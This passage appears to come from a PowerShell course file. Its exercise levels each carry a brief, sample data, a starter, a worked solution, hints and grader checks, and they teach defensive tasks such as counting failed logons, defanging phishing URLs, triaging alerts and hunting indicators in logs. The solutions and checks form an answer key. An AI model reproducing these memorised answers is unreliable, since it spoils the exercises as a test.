  {"TimeCreated": "2025-03-14T02:20:00Z", "Id": 4624, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account was successfully logged on.\n\nSubject:\n\tAccount Name:\t\tWS-042$\n\nLogon Type:\t\t\t3\n\nNew Logon:\n\tAccount Name:\t\tana\n\nNetwork Information:\n\tSource Network Address:\t10.0.4.20"},
  {"TimeCreated": "2025-03-14T02:16:51Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nLogon Type:\t\t\t3\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t192.0.2.44"},
  {"TimeCreated": "2025-03-14T02:16:44Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nLogon Type:\t\t\t3\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tdeploy\n\nNetwork Information:\n\tSource Network Address:\t192.0.2.44"},
  {"TimeCreated": "2025-03-14T02:15:00Z", "Id": 7036, "LogName": "System", "ProviderName": "Service Control Manager", "Level": 4, "LevelDisplayName": "Information", "Message": "The Windows Update service entered the running state."},
  {"TimeCreated": "2025-03-14T02:13:12Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nLogon Type:\t\t\t3\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.9"},
  {"TimeCreated": "2025-03-14T02:13:09Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nLogon Type:\t\t\t3\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.9"},
  {"TimeCreated": "2025-03-14T02:13:05Z", "Id": 4625, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account failed to log on.\n\nSubject:\n\tAccount Name:\t\t-\n\nLogon Type:\t\t\t3\n\nAccount For Which Logon Failed:\n\tAccount Name:\t\tAdministrator\n\nNetwork Information:\n\tSource Network Address:\t203.0.113.9"},
  {"TimeCreated": "2025-03-14T02:12:00Z", "Id": 4625, "LogName": "Microsoft-Windows-Test/Operational", "ProviderName": "Test", "Level": 4, "LevelDisplayName": "Information", "Message": "Not a security event.\n\tAccount Name:\t\tdecoy\n\tAccount Name:\t\tdecoy"}
]
```

```file /host/ps/Get-WinEvent.json case=quiet
[
  {"TimeCreated": "2025-03-15T08:00:00Z", "Id": 4624, "LogName": "Security", "ProviderName": "Microsoft-Windows-Security-Auditing", "Level": 0, "LevelDisplayName": "Information", "Message": "An account was successfully logged on.\n\nSubject:\n\tAccount Name:\t\tWS-042$\n\nNew Logon:\n\tAccount Name:\t\tana"}
]
```

## starter

```powershell starter
$events = Get-WinEvent -FilterHashtable @{ LogName = "Security"; Id = 4625 }
$events[0].Message
```

## solution

```powershell solution
$events = Get-WinEvent -FilterHashtable @{ LogName = "Security"; Id = 4625 } -ErrorAction SilentlyContinue

$accounts = foreach ($e in $events) {
    $names = [regex]::Matches($e.Message, "Account Name:\s+(\S+)")
    $names[1].Groups[1].Value
}

if (-not $accounts) {
    "No failed logons"
} else {
    $accounts |
        Group-Object |
        Sort-Object @{ Expression = "Count"; Descending = $true }, Name |
        ForEach-Object { "$($_.Name): $($_.Count) failed logons" }
}
```

## hints

- `[regex]::Matches($text, "Account Name:\s+(\S+)")` returns every match; `[1]` is the second one, and `.Groups[1].Value` its captured name.
- When nothing matches, `Get-WinEvent` writes an error. `-ErrorAction SilentlyContinue` keeps the output clean; then print `No failed logons`.
- `Group-Object` with no property groups the strings themselves.

## debrief

Parsing `Message` works everywhere but is fragile: the text is localised, so a German server writes `Kontoname`. The robust way is `$e.Properties[5].Value` (TargetUserName for 4625) or the event's XML, which never changes language.

## check

- case main: A night of failures
- case quiet: No failures at all
- require /FilterHashtable/: Filter at the source with -FilterHashtable.

@@@ level ps-59
title: Gone quiet
act: 3
concepts: grouping, latest time, dates
read: ps-dates, ps-collections

## brief

Every computer sends a heartbeat. Each line of `heartbeats.csv` has a `Time` and a `Computer`, in no special order. Find computers whose **latest** heartbeat is **more than 30 minutes** before the latest one in the whole file:

```text
WS-007 last seen 07:15 (105 minutes ago)
```

Print them longest silence first. If they are all fine, print `all computers reporting`.

## files

```file heartbeats.csv
Time,Computer
2025-03-14 08:50,WS-001
2025-03-14 07:15,WS-007
2025-03-14 09:00,WS-042
2025-03-14 08:30,WS-013
2025-03-14 07:00,WS-007
2025-03-14 06:00,WS-001
2025-03-14 08:29,WS-020
```

```file heartbeats.csv case=fine
Time,Computer
2025-03-14 00:10,WS-001
2025-03-13 23:45,WS-002
```

## starter

```powershell starter
$latest = @{}
foreach ($row in Import-Csv heartbeats.csv) {
    $time = [datetime]$row.Time
}
```

## solution

```powershell solution
$latest = @{}
foreach ($row in Import-Csv heartbeats.csv) {
    $time = [datetime]$row.Time
    if (-not $latest.ContainsKey($row.Computer) -or $time -gt $latest[$row.Computer]) {
        $latest[$row.Computer] = $time
    }
}

$now = $latest.Values | Sort-Object | Select-Object -Last 1
$quiet = @($latest.Keys | Where-Object { ($now - $latest[$_]).TotalMinutes -gt 30 } | Sort-Object { $latest[$_] })

if ($quiet.Count -eq 0) { "all computers reporting" }
foreach ($computer in $quiet) {
    $minutes = ($now - $latest[$computer]).TotalMinutes
    "$computer last seen $($latest[$computer].ToString('HH:mm')) ($minutes minutes ago)"
}
```

## hints

- Keep the newest time for each computer in a hashtable. Only replace it when the new time is later.
- "Now" is the latest of all those times.
- `($now - $time).TotalMinutes` is the length of the silence. `Minutes` alone would drop the hours.

## debrief

A silent computer may be switched off, or somebody may have switched off the thing that was watching it. Either way, silence is worth an alert of its own.

## check

- case main: Two quiet computers, and one at exactly 30
- case fine: Either side of midnight

@@@ level ps-10
title: Defang
act: 3
concepts: [regex]::Matches, [uri], -replace, Select-Object -Unique
read: ps-regex, ps-strings

## brief

A phishing email has been reported. Pull every URL out of `report.eml`, without repeats and in the order they first appear, and **defang** each one so nobody can click it by accident:

- the leading `http` becomes `hxxp`
- every `.` in the **host name** becomes `[.]` (the path is left alone)

```text
hxxps://login-kestrel[.]example/verify?user=ana
```

A URL ends at whitespace, a quote or `<`/`>`. Trailing `.`, `,` or `)` belong to the sentence, not the URL: trim them. Finish with `N unique URLs`.

## files

```file report.eml
From: "IT Service Desk" <it-support@kestrel-helpdesk.example>
Subject: Action required: password expiry

Your password expires today. Sign in at https://login-kestrel.example/verify?user=ana to keep it.
If that fails, use http://203.0.113.50/reset.php.
(Backup link: https://login-kestrel.example/verify?user=ana)
<a href="https://cdn.files-share.example/doc/invoice.html">View invoice</a>
```

```file report.eml case=more
Click https://a.b.example/one, then https://a.b.example/two.
HTTPS://SHOUTY.EXAMPLE/X is the same as nothing else.
```

## starter

```powershell starter
$text = Get-Content report.eml -Raw
$found = [regex]::Matches($text, "https?://[^\s""'<>]+") | ForEach-Object { $_.Value }
$found
```

## solution

```powershell solution
$text = Get-Content report.eml -Raw
$found = [regex]::Matches($text, "https?://[^\s""'<>]+") | ForEach-Object { $_.Value.TrimEnd(".", ",", ")") }
$unique = @($found | Select-Object -Unique)

foreach ($url in $unique) {
    $hostName = ([uri]$url).Host
    $defanged = $url -replace "^http", "hxxp"
    $index = $defanged.ToLower().IndexOf($hostName)
    $defanged.Substring(0, $index) + $defanged.Substring($index, $hostName.Length).Replace(".", "[.]") + $defanged.Substring($index + $hostName.Length)
}
"$($unique.Count) unique URLs"
```

## hints

- `.TrimEnd(".", ",", ")")` removes those characters from the end only.
- `Select-Object -Unique` drops repeats and keeps first-seen order.
- `([uri]$url).Host` gives the host name, lower-cased; find where it starts with `$url.ToLower().IndexOf($hostName)`, then rebuild the URL from three `Substring` pieces.
- `-replace "^http", "hxxp"` is case-insensitive, so `HTTPS://` becomes `hxxpS://`.

## debrief

Defanging (`hxxp`, `[.]`) is standard practice in tickets, chat and reports: mail clients and chat apps auto-link anything that looks like a URL, and one stray click on a live phishing link can undo an investigation.

## check

- case main: The reported email
- case more: Punctuation and capitals

@@@ level ps-60
title: Night shift
act: 3
concepts: DayOfWeek, hours, Import-Csv
read: ps-dates, ps-csv

## brief

The office is open **Monday to Friday, 07:00 to 19:00**. From `logons.csv`, print every logon outside those hours, in the order given, with the reason:

```text
ana 2025-03-15 10:20 weekend
ben 2025-03-14 02:41 night
```

07:00 is inside and 19:00 is outside. A night logon on a weekend is `weekend`. Accounts that start with `svc_` work at all hours, so skip them. Finish with `2 to check`.

## files

```file logons.csv
User,Time
ana,2025-03-14 08:59
ana,2025-03-15 10:20
svc_backup,2025-03-14 02:00
ben,2025-03-14 02:41
```

```file logons.csv case=edges
User,Time
cat,2025-03-17 07:00
cat,2025-03-17 06:59
dan,2025-03-14 18:59
dan,2025-03-14 19:00
svcadmin,2025-03-16 03:00
```

## starter

```powershell starter
foreach ($logon in Import-Csv logons.csv) {
    $time = [datetime]$logon.Time
    "$($logon.User) $($time.DayOfWeek) $($time.Hour)"
}
```

## solution

```powershell solution
$count = 0
foreach ($logon in Import-Csv logons.csv) {
    if ($logon.User -like "svc_*") { continue }
    $time = [datetime]$logon.Time
    $reason = $null
    if ($time.DayOfWeek -in "Saturday", "Sunday") { $reason = "weekend" }
    elseif ($time.Hour -lt 7 -or $time.Hour -ge 19) { $reason = "night" }
    if ($reason) {
        "$($logon.User) $($logon.Time) $reason"
        $count++
    }
}
"$count to check"
```

## hints

- Run the starter to see what `DayOfWeek` and `Hour` give you.
- Test the weekend first, so that it wins.
- 19:00 has an `Hour` of 19, so the night starts at `-ge 19`.
- `continue` skips the rest of this turn.

## debrief

A rule like this needs to know your people. Someone working late before a deadline is not an attack, but `svcadmin` on a Sunday, an account name made to **look** like a service, may well be.

## check

- case main: One night, one weekend
- case edges: On the hour, and a lookalike service account

@@@ level ps-11
title: Alert queue
act: 3
concepts: ConvertFrom-Json, Where-Object, Group-Object, ordered output
read: ps-json

## brief

`alerts.json` is an export of endpoint alerts. Ignore alerts whose `status` is `Resolved`. Then print:

1. a count for each severity, always in the order `High`, `Medium`, `Low`, including zeros
2. every open **High** alert as `DEVICE: title`, oldest first (by `createdDateTime`)

```text
High: 2
Medium: 1
Low: 0
WS-042: Suspicious PowerShell command line
WS-017: Credential dumping tool detected
```

## files

```file alerts.json
[
  {"id": "da01", "title": "Suspicious PowerShell command line", "severity": "High", "deviceName": "WS-042", "status": "New", "createdDateTime": "2025-03-14T02:41:40Z"},
  {"id": "da02", "title": "Unusual sign-in location", "severity": "Medium", "deviceName": "WS-042", "status": "InProgress", "createdDateTime": "2025-03-14T02:42:10Z"},
  {"id": "da03", "title": "Ransomware behaviour blocked", "severity": "High", "deviceName": "WS-011", "status": "Resolved", "createdDateTime": "2025-03-13T18:00:00Z"},
  {"id": "da04", "title": "Credential dumping tool detected", "severity": "High", "deviceName": "WS-017", "status": "New", "createdDateTime": "2025-03-14T03:05:00Z"},
  {"id": "da05", "title": "Potentially unwanted application", "severity": "Low", "deviceName": "WS-030", "status": "Resolved", "createdDateTime": "2025-03-12T09:00:00Z"},
  {"id": "da06", "title": "Informational: new admin tool", "severity": "Informational", "deviceName": "WS-030", "status": "New", "createdDateTime": "2025-03-14T04:00:00Z"}
]
```

```file alerts.json case=calm
[
  {"id": "db01", "title": "Potentially unwanted application", "severity": "Low", "deviceName": "WS-030", "status": "New", "createdDateTime": "2025-03-15T09:00:00Z"},
  {"id": "db02", "title": "Old malware", "severity": "High", "deviceName": "WS-001", "status": "Resolved", "createdDateTime": "2025-03-01T09:00:00Z"}
]
```

## starter

```powershell starter
$alerts = Get-Content alerts.json -Raw | ConvertFrom-Json
$alerts | Select-Object title, severity, status
```

## solution

```powershell solution
$alerts = Get-Content alerts.json -Raw | ConvertFrom-Json
$open = @($alerts | Where-Object { $_.status -ne "Resolved" })

foreach ($level in "High", "Medium", "Low") {
    $count = @($open | Where-Object { $_.severity -eq $level }).Count
    "${level}: $count"
}

$open |
    Where-Object { $_.severity -eq "High" } |
    Sort-Object createdDateTime |
    ForEach-Object { "$($_.deviceName): $($_.title)" }
```

## hints

- `Get-Content -Raw` reads the whole file as one string, which is what `ConvertFrom-Json` wants.
- Loop over the fixed list `"High", "Medium", "Low"` so the order never changes and zeros still print.
- `@( ... ).Count` counts safely even when nothing matches.

## debrief

Sorting a queue by severity, then age, is the heart of SOC triage. The resolved ransomware alert is a reminder that "resolved" deserves a second look on the same device: attackers often come back.

## check

- case main: The alert export
- case calm: A quiet queue

@@@ level ps-12
title: IOC hunt
act: 3
concepts: Select-String, -SimpleMatch, MatchInfo, -f
read: ps-select-string

## brief

Threat intelligence sent indicators (`iocs.txt`: domains and IPs, one per line). Search every `.log` file in `logs\` for them and print each hit, in file then line order:

```text
dns.log:2: evil-cdn.example
```

Then print `N hits in M files`.

Indicators contain dots, and in a regular expression `.` matches **any** character: `evil-cdn.example` would also match `evil-cdnXexample`. Use `-SimpleMatch` so the indicators are matched literally.

## files

```file iocs.txt
evil-cdn.example
203.0.113.50
update-check.example
```

```file logs/dns.log
2025-03-14T02:40:01Z query A intranet.kestrel.example from 10.0.4.20
2025-03-14T02:41:44Z query A evil-cdn.example from 10.0.4.42
2025-03-14T02:41:45Z query A evil-cdnXexample.net from 10.0.4.42
```

```file logs/proxy.log
2025-03-14T02:41:46Z 10.0.4.42 GET http://203.0.113.50/stage2.ps1 200
2025-03-14T02:42:00Z 10.0.4.42 GET https://update-check.example/v2 200
2025-03-14T02:43:00Z 10.0.4.20 GET https://www.kestrel.example/ 200
```

```file logs/readme.txt
evil-cdn.example appears here but this is not a log file.
```

```file logs/auth.log case=more
2025-03-15T01:00:00Z failed login from 203.0.113.50
2025-03-15T01:00:00Z failed login from 203.0.113.5
2025-03-15T01:00:01Z failed login from 203.0.113.500
```

## starter

```powershell starter
$iocs = Get-Content iocs.txt
Select-String -Path logs\*.log -Pattern $iocs
```

## solution

```powershell solution
$iocs = Get-Content iocs.txt
$hits = @(Select-String -Path logs\*.log -Pattern $iocs -SimpleMatch)

foreach ($hit in $hits) {
    "{0}:{1}: {2}" -f $hit.Filename, $hit.LineNumber, $hit.Pattern
}
$files = @($hits | Select-Object -ExpandProperty Filename -Unique)
"$($hits.Count) hits in $($files.Count) files"
```

## hints

- `-Pattern` accepts an array, so one `Select-String` checks every indicator.
- Each result is a `MatchInfo` with `Filename`, `LineNumber`, `Line` and `Pattern` (the indicator that matched).
- `"{0}:{1}: {2}" -f a, b, c` fills in the numbered slots.
- `Select-Object -ExpandProperty Filename -Unique` gives the distinct file names.

## debrief

Look at the hidden case: `203.0.113.500` contains `203.0.113.50` as text. Substring matching on IPs over-reports, so mature tools match whole tokens (`\b203\.0\.113\.50\b`) or parse the field first. Literal matching fixes one class of false positive; boundaries fix the next.

## check

- case main: The day's logs
- case more: Another log
- require /SimpleMatch/: Match the indicators literally with -SimpleMatch.

@@@ level ps-26
title: Your first class
act: 4
concepts: class, properties, constructor, $this
read: ps-classes

## brief

Write a class `Machine`:

- properties `[string]$Name`, `[int[]]$Ports` (starts empty) and `[int]$Risk` (starts at 0)
- a constructor that takes the name
- `OpenPort([int]$port)`, which returns nothing, adds a port once, and raises `Risk` by 40 for ports 23 and 3389 or by 10 for others
- `Summary()`, which returns text like `web01: 2 ports, risk 50`

## starter

```powershell starter
class Machine {
    [string]$Name

    [string] Summary() {
        return $this.Name
    }
}
```

## solution

```powershell solution
class Machine {
    [string]$Name
    [int[]]$Ports = @()
    [int]$Risk = 0

    Machine([string]$name) {
        $this.Name = $name
    }

    [void] OpenPort([int]$port) {
        if ($this.Ports -contains $port) { return }
        $this.Ports += $port
        if ($port -in 23, 3389) { $this.Risk += 40 } else { $this.Risk += 10 }
    }

    [string] Summary() {
        return "$($this.Name): $($this.Ports.Count) ports, risk $($this.Risk)"
    }
}
```

```powershell tail
$web = [Machine]::new("web01")
$old = [Machine]::new("old01")
$web.OpenPort(80)
$web.OpenPort(23)
$web.OpenPort(80)
$web.Summary()
$web.Ports -join ","
$old.Summary()
$old.OpenPort(3389)
@($web, $old) | Sort-Object Name | ForEach-Object { $_.Summary() }
```

## hints

- The constructor has the same name as the class, and no return type.
- Inside a class, properties always need `$this.`: `$this.Name`.
- Mark a method that returns nothing with `[void]`.
- In a method, only `return` sends a value back. Loose values are thrown away, unlike in a function.

## debrief

Use `[pscustomobject]` for plain data. Reach for a class when the data has rules, or actions that belong with it. The declared types help too: `$web.Risk = "high"` fails at once.

## check

- case main: Two machines that stay separate
- require /class\s+Machine/i: Write a class called Machine.

@@@ level ps-27
title: Shared counter
act: 4
concepts: static, overloads, ToString()
read: ps-classes

## brief

Write a class `Ticket` with `[int]$Number`, `[string]$Title` and `[string]$Owner`:

- two constructors: `Ticket(title)`, where the owner is `nobody`, and `Ticket(title, owner)`
- numbers are given out automatically: 1, 2, 3. Keep the last one in a **static** property `Last`.
- a **static** method `Parse(line)`, which builds a ticket from `title|owner`, or from just `title`
- `ToString()`, so that `"$ticket"` gives `#1 Odd login (ana)`

## starter

```powershell starter
class Ticket {
    [int]$Number
    [string]$Title
    [string]$Owner = "nobody"

    Ticket([string]$title) {
        $this.Title = $title
    }
}
```

## solution

```powershell solution
class Ticket {
    static [int]$Last = 0
    [int]$Number
    [string]$Title
    [string]$Owner

    Ticket([string]$title) {
        $this.Setup($title, "nobody")
    }

    Ticket([string]$title, [string]$owner) {
        $this.Setup($title, $owner)
    }

    hidden [void] Setup([string]$title, [string]$owner) {
        [Ticket]::Last++
        $this.Number = [Ticket]::Last
        $this.Title = $title
        $this.Owner = $owner
    }

    static [Ticket] Parse([string]$line) {
        $parts = $line -split "\|"
        if ($parts.Count -gt 1) { return [Ticket]::new($parts[0], $parts[1]) }
        return [Ticket]::new($parts[0])
    }

    [string] ToString() {
        return "#$($this.Number) $($this.Title) ($($this.Owner))"
    }
}
```

```powershell tail
$a = [Ticket]::new("Odd login", "ana")
$b = [Ticket]::new("Slow disk")
$c = [Ticket]::Parse("Phishing report|ben")
$d = [Ticket]::Parse("Lost badge")
"$a"; "$b"; "$c"; "$d"
"last number: $([Ticket]::Last)"
$a.Owner = "cat"
$a.ToString()
```

## hints

- A static member belongs to the class, not to one object: `[Ticket]::Last`.
- Two constructors with different parameters can sit side by side.
- PowerShell constructors cannot call each other. Put shared work in a `hidden` method.
- `-split "\|"` needs the backslash, because `|` is special in a pattern.

## debrief

A `Parse` method that builds an object from text is a pattern you will see all over .NET, in `[int]::Parse` and `[datetime]::Parse` for example. Give your own objects a `ToString()` and they become readable in every log line.

## check

- case main: Four tickets made in three ways

@@@ level ps-28
title: Family of checks
act: 4
concepts: inheritance, : base(), overriding
read: ps-classes

## brief

`Check` is the parent class and is finished. Write two children, each with a `Test` that returns `$true` when the machine **fails** the check:

- `PortCheck(port)`: named `port <n> open`. Fails if the machine's `Ports` contain that port.
- `AgeCheck(days)`: named `no patch in <n> days`. Fails if `DaysSincePatch` is **more than** `days`.

Then write `Invoke-Check -Checks <list> -Machines <list>`, which returns `<machine>: <check name>` for every failure. It should not know which kind of check it has.

## starter

```powershell starter
class Check {
    [string]$Name

    Check([string]$name) {
        $this.Name = $name
    }

    [bool] Test([object]$machine) {
        throw "$($this.GetType().Name) needs its own Test"
    }
}

function Invoke-Check {
    param([object[]]$Checks, [object[]]$Machines)
}
```

## solution

```powershell solution
class Check {
    [string]$Name

    Check([string]$name) {
        $this.Name = $name
    }

    [bool] Test([object]$machine) {
        throw "$($this.GetType().Name) needs its own Test"
    }
}

class PortCheck : Check {
    [int]$Port

    PortCheck([int]$port) : base("port $port open") {
        $this.Port = $port
    }

    [bool] Test([object]$machine) {
        return $machine.Ports -contains $this.Port
    }
}

class AgeCheck : Check {
    [int]$Days

    AgeCheck([int]$days) : base("no patch in $days days") {
        $this.Days = $days
    }

    [bool] Test([object]$machine) {
        return $machine.DaysSincePatch -gt $this.Days
    }
}

function Invoke-Check {
    param([object[]]$Checks, [object[]]$Machines)
    foreach ($machine in $Machines) {
        foreach ($check in $Checks) {
            if ($check.Test($machine)) { "$($machine.Name): $($check.Name)" }
        }
    }
}
```

```powershell tail
$machines = @(
    [pscustomobject]@{ Name = "web01"; Ports = @(80, 443); DaysSincePatch = 30 }
    [pscustomobject]@{ Name = "old01"; Ports = @(23, 80); DaysSincePatch = 400 }
    [pscustomobject]@{ Name = "lab01"; Ports = @(); DaysSincePatch = 31 }
)
$checks = @([PortCheck]::new(23), [AgeCheck]::new(30))
Invoke-Check -Checks $checks -Machines $machines
$checks[0] -is [Check]
$checks[1].Name
try { [Check]::new("bare").Test($machines[0]) } catch { "error: $($_.Exception.Message)" }
```

## hints

- `class PortCheck : Check` makes a child of `Check`.
- `PortCheck([int]$port) : base("port $port open")` passes the name up to the parent's constructor.
- A method with the same name and parameters replaces the parent's version.
- `Invoke-Check` only needs `.Name` and `.Test()`, which every check has.

## debrief

New kinds of check can be added without touching `Invoke-Check`. That is the real point of inheritance: the code in the middle stays still while the edges grow.

## check

- case main: Two kinds of check on three machines
- require /:\s*Check\b/i: PortCheck and AgeCheck should inherit from Check.

@@@ level ps-29
title: No bad values
act: 4
concepts: enum, ValidateRange, ValidateSet
read: ps-validation, ps-classes

## brief

Let PowerShell refuse bad input for you.

1. An `enum` called `Severity` with `Low = 1`, `Medium = 5`, `High = 9`.
2. A function `New-Finding` with:
   - `-Title`: required, and not empty
   - `-Severity`: of type `[Severity]`, default `Medium`
   - `-Port`: a whole number from 1 to 65535, default 443
   - `-Status`: only `open`, `fixed` or `accepted`, default `open`

It returns a `[pscustomobject]` with `Title`, `Severity`, `Port`, `Status` and `Score` (the severity as a number). Use validation attributes, not `if` statements.

## starter

```powershell starter
enum Severity {
    Low
    High
}

function New-Finding {
    param(
        [string]$Title,
        [string]$Severity
    )
    [pscustomobject]@{ Title = $Title }
}
```

## solution

```powershell solution
enum Severity {
    Low = 1
    Medium = 5
    High = 9
}

function New-Finding {
    param(
        [Parameter(Mandatory)]
        [ValidateNotNullOrEmpty()]
        [string]$Title,

        [Severity]$Severity = [Severity]::Medium,

        [ValidateRange(1, 65535)]
        [int]$Port = 443,

        [ValidateSet("open", "fixed", "accepted")]
        [string]$Status = "open"
    )
    [pscustomobject]@{
        Title    = $Title
        Severity = $Severity
        Port     = $Port
        Status   = $Status
        Score    = [int]$Severity
    }
}
```

```powershell tail
function Show($f) { "$($f.Title) | $($f.Severity) | $($f.Port) | $($f.Status) | $($f.Score)" }
Show (New-Finding -Title "Telnet open" -Severity High -Port 23)
Show (New-Finding "Weak cipher")
Show (New-Finding -Title "Old kernel" -Severity 1 -Status fixed)
$tries = [ordered]@{
    "empty title"  = { New-Finding -Title "" }
    "bad severity" = { New-Finding -Title x -Severity Huge }
    "port 0"       = { New-Finding -Title x -Port 0 }
    "port 70000"   = { New-Finding -Title x -Port 70000 }
    "bad status"   = { New-Finding -Title x -Status maybe }
}
foreach ($name in $tries.Keys) {
    try { $null = & $tries[$name]; "$name was accepted" } catch { "$name was refused" }
}
(New-Finding -Title a -Severity High).Severity -gt [Severity]::Low
[enum]::GetNames([Severity]) -join ","
```

## hints

- Give each enum member a value: `Low = 1`.
- `[ValidateRange(1, 65535)]` goes on the line above the parameter it guards.
- `[ValidateSet("open", "fixed", "accepted")]` also gives tab completion in a real shell.
- `[Parameter(Mandatory)]` makes a parameter required.
- `[int]$Severity` turns an enum member into its number.

## debrief

Attributes state the rules where everyone can see them, and the shell enforces them before your code runs. The user gets a clear message, and you never write the same `if` again.

## check

- case main: Three good findings and five bad ones
- require /ValidateSet[\s\S]*|ValidateRange[\s\S]*/: Use validation attributes.

@@@ level ps-30
title: In the pipe
act: 4
concepts: begin, process, end, ValueFromPipeline
read: ps-pipeline, ps-functions

## brief

Write `Measure-Login`, a function that takes its input from the pipeline as real cmdlets do.

- `-Event` receives objects with `User` and `Result`, from the pipeline
- `-Threshold`, default 3
- for each `fail`, count it against the user. The moment a user reaches the threshold, **output** `<user> reached <n>`, once per user.
- after the last event, output `<n> events, <m> users over`

It must work as a stream: the first warning has to come out before later events are read.

## starter

```powershell starter
function Measure-Login {
    param(
        [Parameter(ValueFromPipeline)]
        [object]$Event,
        [int]$Threshold = 3
    )
    "$($Event.User) $($Event.Result)"
}
```

## solution

```powershell solution
function Measure-Login {
    param(
        [Parameter(ValueFromPipeline)]
        [object]$Event,
        [int]$Threshold = 3
    )
    begin {
        $fails = @{}
        $total = 0
        $over = 0
    }
    process {
        $total++
        if ($Event.Result -eq "fail") {
            $fails[$Event.User]++
            if ($fails[$Event.User] -eq $Threshold) {
                $over++
                "$($Event.User) reached $Threshold"
            }
        }
    }
    end {
        "$total events, $over users over"
    }
}
```

```powershell tail
$events = "ana fail", "root fail", "ana ok", "root fail", "ana fail", "root fail", "root fail", "ana fail" | ForEach-Object {
    $user, $result = $_ -split " "
    [pscustomobject]@{ User = $user; Result = $result }
}
$events | Measure-Login
"---"
$events | Measure-Login -Threshold 2
"---"
$events | Where-Object User -eq "nobody" | Measure-Login
```

## hints

- `begin` runs once before any input, `process` once for each item, and `end` once after the last.
- With no blocks at all, the whole function body is the `end` block. It would see only the last item.
- `$fails[$user]++` works even when the key is new.
- Testing `-eq $Threshold` rather than `-ge` gives one warning per user.

## debrief

Functions built this way chain with `Where-Object`, `Sort-Object` and everything else. They also handle logs of any size, since only one event is held at a time.

## check

- case main: Two thresholds and an empty pipe
- require /process\s*\{/i: Use a process block.

@@@ level ps-31
title: Name your errors
act: 4
concepts: exception classes, typed catch, order
read: ps-errors, ps-classes

## brief

A caller should be able to tell a missing case from a locked one. Write:

- `CaseNotFound`, a class that inherits from `System.Exception`, with an `[int]$Number` property. Its message is `case <n> not found`.
- `CaseLocked`, the same but with a `[string]$Owner`, and the message `locked by <owner>`.
- `Open-Case -Cases <hashtable> -Number <int>`. `$Cases[7]` is the owner's name, or an empty string if nobody has it open. Throw the right exception, or return `case <n> opened`.
- `Get-CaseStatus`, with the same parameters. It calls `Open-Case` and returns `opened`, `missing 9` (the number, from the exception) or `ask ana` (the owner, from the exception). Any other error must go through.

## starter

```powershell starter
class CaseNotFound : System.Exception {
    [int]$Number
}

function Open-Case {
    param([hashtable]$Cases, [int]$Number)
    "case $Number opened"
}

function Get-CaseStatus {
    param([hashtable]$Cases, [int]$Number)
    $null = Open-Case -Cases $Cases -Number $Number
    "opened"
}
```

## solution

```powershell solution
class CaseNotFound : System.Exception {
    [int]$Number

    CaseNotFound([int]$number) : base("case $number not found") {
        $this.Number = $number
    }
}

class CaseLocked : System.Exception {
    [string]$Owner

    CaseLocked([string]$owner) : base("locked by $owner") {
        $this.Owner = $owner
    }
}

function Open-Case {
    param([hashtable]$Cases, [int]$Number)
    if ($null -eq $Cases) { throw "no case list" }
    if (-not $Cases.ContainsKey($Number)) { throw [CaseNotFound]::new($Number) }
    if ($Cases[$Number]) { throw [CaseLocked]::new($Cases[$Number]) }
    "case $Number opened"
}

function Get-CaseStatus {
    param([hashtable]$Cases, [int]$Number)
    try {
        $null = Open-Case -Cases $Cases -Number $Number
        "opened"
    }
    catch [CaseNotFound] {
        "missing $($_.Exception.Number)"
    }
    catch [CaseLocked] {
        "ask $($_.Exception.Owner)"
    }
}
```

```powershell tail
$cases = @{ 7 = "ana"; 8 = "" }
Open-Case -Cases $cases -Number 8
foreach ($n in 7, 8, 9) { "$n $(Get-CaseStatus -Cases $cases -Number $n)" }
try { Open-Case -Cases $cases -Number 7 } catch { $_.Exception.Message; $_.Exception.GetType().Name }
try { Open-Case -Cases $cases -Number 40 } catch [CaseNotFound] { $_.Exception.Message }
function Open-Case { param($Cases, $Number) throw "disk error" }
try { Get-CaseStatus -Cases $cases -Number 7 } catch { "went through: $($_.Exception.Message)" }
```

## hints

- `: base("case $number not found")` sets the message.
- `throw [CaseNotFound]::new($Number)` throws your own type.
- One `try` can have several `catch` blocks, each with a type in square brackets.
- Leave out a plain `catch`, so that unknown errors carry on up to the caller.

## debrief

Checking the **type** of an error beats searching its message, which can change with the next version or the user's language. Catch what you can handle, and let the rest through.

## check

- case main: Open, locked, missing and an unexpected error

@@@ level ps-32
title: Code as a value
act: 4
concepts: script blocks, &, higher-order functions
read: ps-functions

## brief

A script block is code you can store and pass around. Write three functions:

- `Invoke-Retry -Action <scriptblock> -Times <int>`: run the action and return its result. If it throws, output `attempt <n> failed: <message>` and try again. After the last failure, let the error through.
- `Select-Where -Items <object[]> -Test <scriptblock>`: return the items for which the test, called with the item as its argument, is true.
- `New-Counter`: return a **script block** which gives 1, 2, 3 each time it is called. Two counters must not affect each other.

Do not use `Where-Object`.

## starter

```powershell starter
function Invoke-Retry {
    param([scriptblock]$Action, [int]$Times)
    & $Action
}

function Select-Where {
    param([object[]]$Items, [scriptblock]$Test)
    $Items
}

function New-Counter {
    return { 1 }
}
```

## solution

```powershell solution
function Invoke-Retry {
    param([scriptblock]$Action, [int]$Times)
    for ($attempt = 1; $attempt -le $Times; $attempt++) {
        try {
            return & $Action
        }
        catch {
            "attempt $attempt failed: $($_.Exception.Message)"
            if ($attempt -eq $Times) { throw }
        }
    }
}

function Select-Where {
